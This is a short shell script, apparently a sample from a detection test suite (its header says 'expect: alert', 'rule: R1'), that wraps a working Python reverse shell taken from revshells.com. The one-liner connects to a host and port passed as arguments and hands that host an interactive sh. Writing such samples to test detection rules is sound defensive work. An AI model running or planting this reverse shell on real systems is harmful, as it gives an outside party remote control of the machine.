#!/bin/sh
# @file python-subprocess.sh
# @brief Python starts sh with the connection given as the three standard descriptors of the child.
# @author Santiago Caicedo
#
# source: revshells.com, Python3 #2
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import socket,subprocess,sys;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((sys.argv[1],int(sys.argv[2])));subprocess.call(["sh","-i"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())' "$1" "$2"
